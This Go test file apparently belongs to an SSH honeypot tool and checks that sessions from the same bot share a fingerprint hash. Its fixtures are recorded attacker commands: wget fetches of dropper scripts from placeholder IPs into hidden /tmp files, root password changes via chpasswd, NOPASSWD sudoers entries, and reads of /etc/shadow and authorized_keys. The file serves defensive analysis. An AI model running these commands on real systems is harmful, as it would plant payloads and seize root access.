package fingerprint

import (
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestSameBotDifferentC2AndCanariesSharePersonalityHash(t *testing.T) {
	b1 := &ingest.SessionBundle{
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 98127412; uname -a"},
			{Kind: "cmd", Input: "wget http://198.51.100.4/bins.sh -O /tmp/.x8f92a && chmod +x /tmp/.x8f92a"},
			{Kind: "cmd", Input: "echo 'root:Sup3rS3cret!' | chpasswd"},
		},
	}
	b2 := &ingest.SessionBundle{
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 'root:OtherPass99' | chpasswd"},
			{Kind: "cmd", Input: "wget http://203.0.113.99/dropper.sh -O /tmp/.k91z00 && chmod +x /tmp/.k91z00"},
			{Kind: "cmd", Input: "echo 11223344; uname -a"},
		},
	}

	r1 := Compute(b1)
	r2 := Compute(b2)

	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching personality hashes:\nr1=%s (%q)\nr2=%s (%q)", r1.PersonalityHash, r1.CanonicalText, r2.PersonalityHash, r2.CanonicalText)
	}
	if r1.ExactHash == r2.ExactHash {
		t.Fatalf("expected different exact hashes for different C2 URLs")
	}
	if len(r1.C2Hosts) != 1 || r1.C2Hosts[0] != "198.51.100.4" {
		t.Fatalf("expected C2 host 198.51.100.4, got %v", r1.C2Hosts)
	}
	if !r1.NeedsLLMRoast {
		t.Fatalf("expected NeedsLLMRoast=true for command-bearing session")
	}
}

func TestZeroCommandSessionGetsStaticDoorbellDitcher(t *testing.T) {
	res := Compute(&ingest.SessionBundle{
		AuthMethod:    "password",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
	})
	if res.NeedsLLMRoast {
		t.Fatalf("expected NeedsLLMRoast=false for empty session")
	}
	if res.StaticName != "The Doorbell Ditcher" {
		t.Fatalf("unexpected static name %q", res.StaticName)
	}
}

func TestSameBotDifferentUsernamesSharePersonalityHash(t *testing.T) {
	b1 := &ingest.SessionBundle{
		User:     "ubuntu",
		AuthUser: "ubuntu",
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 'ubuntu:Sup3rS3cret!' | chpasswd"},
			{Kind: "cmd", Input: "chpasswd 2>/dev/null <<'__GPW__'\nubuntu:KvV8R93brLec\n__GPW__"},
			{Kind: "cmd", Input: "mkdir -p /home/ubuntu/.ssh && chown -R ubuntu:ubuntu /home/ubuntu/.ssh"},
			{Kind: "cmd", Input: "passwd ubuntu"},
			{Kind: "cmd", Input: `echo "ubuntu ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers`},
			{Kind: "cmd", Input: "pkill -u ubuntu; grep ubuntu /etc/passwd"},
			{Kind: "cmd", Input: "cat ~ubuntu/.ssh/authorized_keys"},
		},
	}
	b2 := &ingest.SessionBundle{
		User:     "ec2-user",
		AuthUser: "ec2-user",
		Events: []ingest.Event{
			{Kind: "cmd", Input: "echo 'ec2-user:OtherPass99!' | chpasswd"},
			{Kind: "cmd", Input: "chpasswd 2>/dev/null <<'__GPW__'\nec2-user:XyZ987654321\n__GPW__"},
			{Kind: "cmd", Input: "mkdir -p /home/ec2-user/.ssh && chown -R ec2-user:ec2-user /home/ec2-user/.ssh"},
			{Kind: "cmd", Input: "passwd ec2-user"},
			{Kind: "cmd", Input: `echo "ec2-user ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers`},
			{Kind: "cmd", Input: "pkill -u ec2-user; grep ec2-user /etc/passwd"},
			{Kind: "cmd", Input: "cat ~ec2-user/.ssh/authorized_keys"},
		},
	}

	r1 := Compute(b1)
	r2 := Compute(b2)

	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching personality hashes across usernames:\nr1=%s\n%s\n---\nr2=%s\n%s",
			r1.PersonalityHash, r1.CanonicalText, r2.PersonalityHash, r2.CanonicalText)
	}
}

func TestUsernameScrubbingPreservesShellCommandsAndPaths(t *testing.T) {
	cases := []struct {
		name  string
		user  string
		input string
		want  string
	}{
		{"test builtin", "test", "test -f /tmp/abc && echo ok", "test -f /tmp/<TMPFILE> && echo ok"},
		{"id command", "id", "id; uname -a", "id; uname -a"},
		{"bin in PATH", "bin", "PATH=/usr/bin:/bin /bin/sh -c id", "PATH=/usr/bin:/bin /bin/sh -c id"},
		{"ssh dotdir and path", "ssh", "mkdir -p ~/.ssh && cat /etc/ssh/sshd_config", "mkdir -p ~/.ssh && cat /etc/ssh/sshd_config"},
		{"etc passwd path", "root", "cat /etc/passwd /etc/shadow", "cat /etc/passwd /etc/shadow"},
		{"mysql verb", "mysql", "mysql -u root -e 'SELECT 1'", "mysql -u root -e 'SELECT 1'"},
		{"restricted user in explicit context", "ssh", "echo 'ssh:pass123' | chpasswd && passwd ssh", "echo '<USER>:<PASS>' | chpasswd && passwd <USER>"},
		{"short user pi", "pi", "passwd pi; grep pi /etc/passwd; cd /home/pi", "passwd <USER>; grep <USER> /etc/passwd; cd /home/<USER>"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := canonicalizeLineForUsers(tc.input, []string{tc.user})
			if got != tc.want {
				t.Fatalf("canonicalizeLineForUsers(%q, [%q]) = %q, want %q", tc.input, tc.user, got, tc.want)
			}
		})
	}
}

func TestPostgresRoleUsernameNormalized(t *testing.T) {
	b1 := &ingest.SessionBundle{
		AuthMethod: "postgres/postgres",
		Events:     []ingest.Event{{Kind: "sql", Input: "ALTER USER postgres WITH PASSWORD 'abc';"}},
	}
	b2 := &ingest.SessionBundle{
		AuthMethod: "postgres/pgadmin",
		Events:     []ingest.Event{{Kind: "sql", Input: "ALTER USER pgadmin WITH PASSWORD 'abc';"}},
	}
	r1 := Compute(b1)
	r2 := Compute(b2)
	if r1.PersonalityHash != r2.PersonalityHash {
		t.Fatalf("expected matching postgres personality hashes:\nr1=%q\nr2=%q", r1.CanonicalText, r2.CanonicalText)
	}
}
